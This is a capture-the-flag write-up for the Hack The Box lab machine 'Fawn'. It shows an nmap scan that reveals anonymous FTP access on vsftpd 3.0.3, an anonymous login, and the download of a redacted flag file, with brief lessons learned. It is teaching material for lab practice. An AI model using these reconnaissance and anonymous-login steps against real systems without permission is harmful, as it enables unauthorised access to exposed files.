# Fawn — HTB Starting Point

| | |
|---|---|
| **Box** | Fawn |
| **Platform** | Starting Point (Tier 0) |
| **Difficulty** | Very Easy |
| **Target OS** | Unix / Linux |
| **Attacker** | Kali Linux |
| **Date** | 2026-12-31 |

## Summary
Fawn runs an FTP server (**vsftpd 3.0.3**) configured to allow **anonymous
login**. Logging in as the anonymous user exposes `flag.txt`, which is
downloaded and read locally. No shell, no privesc — a misconfiguration
(anonymous access) exposes a sensitive file.

## 1. Connect
```bash
sudo openvpn ~/Downloads/*.ovpn
ping -c 4 10.129.140.205
```

## 2. Recon
```bash
nmap -sC -sV 10.129.140.205
# 21/tcp open ftp vsftpd 3.0.3
# | ftp-anon: Anonymous FTP login allowed (FTP code 230)
# |_-rw-r--r-- ... flag.txt
```
The `-sC` default scripts (`ftp-anon`) flagged anonymous login *and* listed `flag.txt`.

## 3. Foothold — anonymous FTP
```bash
ftp 10.129.140.205
# Name: anonymous
# Password: (blank)  ->  230 Login successful
```

## 4. Flag
```bash
ls
get flag.txt     # download to Kali (FTP transfers files; it is NOT a shell)
bye
cat flag.txt     # [flag redacted]
```

## Lessons learned
- The foothold depends on the **service**: Meow = telnet shell (root); Fawn = FTP (anonymous).
- **Scan first, then interact** — `nmap -sC` revealed the whole path.
- FTP transfers files, no shell → **download, then read locally** (`get`, not remote `cat`).
- Anonymous FTP exposing a sensitive file is a real, common misconfiguration.